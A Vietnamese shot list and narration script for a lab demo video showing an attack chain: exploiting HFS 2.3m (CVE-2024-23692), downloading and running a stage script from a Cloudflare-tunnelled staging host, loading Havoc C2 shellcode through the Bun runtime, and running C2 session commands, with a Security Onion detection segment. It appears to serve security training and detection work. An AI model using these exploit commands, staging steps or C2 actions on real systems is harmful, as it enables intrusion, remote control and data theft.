# Kịch bản quay clip — Scenario 7: HFS 2.3m → BYOSI (Bun) → Havoc C2

Mạch clip (theo ghi chú `scenario BYOSI.md`): **init → execution → C2 session check (whoami + upload/download)**.
Thời lượng gợi ý: **2:00–2:30**. File xuất: `demo/scenario7_byosi_final.mp4` (video là file cục bộ, không nằm trong repo).

## A. Chuẩn bị trước khi quay

1. Bật SO VM, Windows 10 VM, WSL. HFS **Server ON** trên Windows (`http://192.168.100.130/` → 200, `Server: HFS 2.3m`).
2. WSL: dựng tunnel (đổi URL mỗi lần tạo tunnel mới → sửa **một biến** `BASE` trong `scripts/stage.bat`):
   - staging: `cd ~/s7stage && python -m http.server 8080` + `cloudflared tunnel --url http://localhost:8080`
   - C2: `cloudflared tunnel --url https://172.22.72.179:443`
3. Havoc: teamserver chạy; listener HTTPS **Hosts = hostname tunnel C2** (PortBind/PortConn 443); đã sinh Demon → `demon.x64.bin` → chạy `xor_pack.py` → `demon.x64.bin.xor` nằm trong `s7stage/`.
4. `C:\Program Files\Bun\bun.exe` có sẵn (nếu mất: chạy `setup_bun_pf.bat` bằng admin), `bun_loader.js` / `run_bun.bat` trên staging đã là bản mới.
5. Havoc client mở sẵn (tab Sessions), terminal WSL, cửa sổ HFS (hoặc desktop Windows), SO console (Alerts/Hunt) — tuỳ phần muốn quay.
6. Dọn trước: `taskkill /F /IM bun.exe` và xoá `C:\Users\windows\stage.lock` nếu còn (để mở đầu clip sạch).

Lưu ý: bản dùng Cloudflare tunnel thì cảm biến chỉ thấy request khai thác HFS trên VMnet2; phần tải file + C2 đi qua VMnet8 — **không** có trên SOC. Nếu muốn quay cả bằng chứng mạng cho C2 thì dùng bản portproxy cũ (192.168.100.1 → WSL).

## B. Shot list

| Thời điểm | Màn hình / hành động | Lời bình gợi ý |
|---|---|---|
| 0:00–0:08 | **Title**: "Kịch bản 7 — HFS 2.3m → BYOSI (Bun) → Havoc C2" | Kịch bản 7: khai thác web, nạp C2 bằng runtime hợp pháp (Bun), rồi kiểm tra session. |
| 0:08–0:22 | Sơ đồ ngắn (hoặc desktop): Windows 10 chạy HFS :80; attacker là WSL2 trên host; staging + C2 qua Cloudflare tunnel | Nạn nhân là Windows 10 chạy HFS 2.3m; kẻ tấn công chạy PoC từ WSL2; hạ tầng tấn công public qua tunnel. |
| 0:22–0:45 | **init**: terminal WSL chạy PoC HFS 1 request → HTTP 200 (trang HFS); nháy màn hình HFS/`stage.bat` xuất hiện. *(ảnh `Pasted image 20270102102131.png`)* | HFS 2.3m dính SSTI CVE-2024-23692. Một request GET đủ để chạy lệnh — kẻ tấn công tải `stage.bat`. |
| 0:45–1:05 | **execution**: chạy `C:\Users\windows\stage.bat` (hoặc exploit gọi thẳng) → tunnel log thấy GET `bun.exe`/`bun_loader.js`/`run_bun.bat`; Task Manager/Process Explorer thấy `bun.exe run bun_loader.js`. *(ảnh `Pasted image 20270102110449.png` — flow)* | Stage tải Bun (binary có chữ ký), loader bằng JS rồi nạp Demon shellcode qua `bun:ffi`. |
| 1:05–1:28 | **C2 session**: Havoc client — session mới (vd Agent `34F90928` authenticated as `DESKTOP-A0IFTCS\windows`, Internal `192.168.182.130`, Process `bun.exe\7116`). *(ảnh `Pasted image 20270102105939.png`)* | Session về trên tiến trình `bun.exe` (signed), không cần ghi shellcode xuống đĩa. |
| 1:28–1:48 | Trong session: chạy `screenshot`, rồi `download C:\Users\windows\bun_loader.js` (log: "Started download … 1.82 kB"). *(ảnh `Pasted image 20270102111334.png`)* | Bước kiểm tra session: chụp màn hình nạn nhân và kéo một file của loader về — xác nhận đọc file được. |
| 1:48–2:10 | Trong session: `whoami` (BOF, không tạo cmd.exe) → output UserName/SID/groups/High Mandatory Level; rồi `bofbelt` → OS 10 Education 19045, IP 192.168.100.130, IsLocalAdmin: Yes, AV/EDR: Windows Defender + Elastic Security, UAC, open windows (HFS…). *(ảnh `Pasted image 20270102111654.png`)* | Session chạy lệnh mà không spawn shell: `whoami` và `bofbelt` cho biết quyền, OS, AV/EDR đang có. |
| 2:10–2:25 | (nếu có) chuyển nhanh sang SO — Hunt/Alerts: rule ET CVE-2024-23692 trên request HFS; hoặc chỉ nêu kết luận | Lớp mạng vẫn ghi được request khai thác; phần tải/C2 qua tunnel không đi qua cảm biến VMnet2. |
| 2:25–2:35 | **Outro** | BYOSI = dùng runtime hợp pháp; cần nêu rõ BYOSI không "qua mặt" EDR vì hành vi/bộ nhớ vẫn bị bắt. |

## C. Lệnh thao tác khi quay

```bash
# init — Khai thác HFS (2 bước, một lần duy nhất)
python3 src/scenarios/s7/scripts/hfs_cve2024_23692.py http://192.168.100.130 \
  "curl.exe -s -o C:\\Users\\windows\\stage.bat https://<staging>.trycloudflare.com/stage.bat"
python3 src/scenarios/s7/scripts/hfs_cve2024_23692.py http://192.168.100.130 \
  "C:\\Users\\windows\\stage.bat"

# C2 session (Havoc client)
screenshot
download C:\Users\windows\bun_loader.js
whoami
bofbelt
```

Chuẩn bị lại cảnh quay (nếu cần quay lại): `taskkill /F /IM bun.exe` trên Windows, xoá `stage.lock`, xoá session cũ trong Havoc client; nếu đổi tunnel thì sửa `BASE` trong `stage.bat` và sinh lại Demon → `xor_pack.py`.

## D. Ảnh tham chiếu trong ghi chú gốc

Đã copy vào `src/scenarios/s7/evidence/`:

- `s7-03-poc.png` — PoC `--show` trả `desktop-a0iftcs\windows` (init)
- `s7-04-flow.png` — log staging GET stage.bat / bun_loader.js / run_bun.bat / demon.x64.bin.xor
- `s7-05-session-download.png` — Havoc client: session bun.exe 7116 + screenshot (Elastic Defend)
- `s7-06-whoami.png` — Havoc console: session 34F90928, screenshot, download bun_loader.js, whoami
- `s7-07-so-alerts.png` — SO Alerts 1 giờ: 89 alert / 6 nhóm (CVE-2024-23692 24, Rejetto response 25, …)
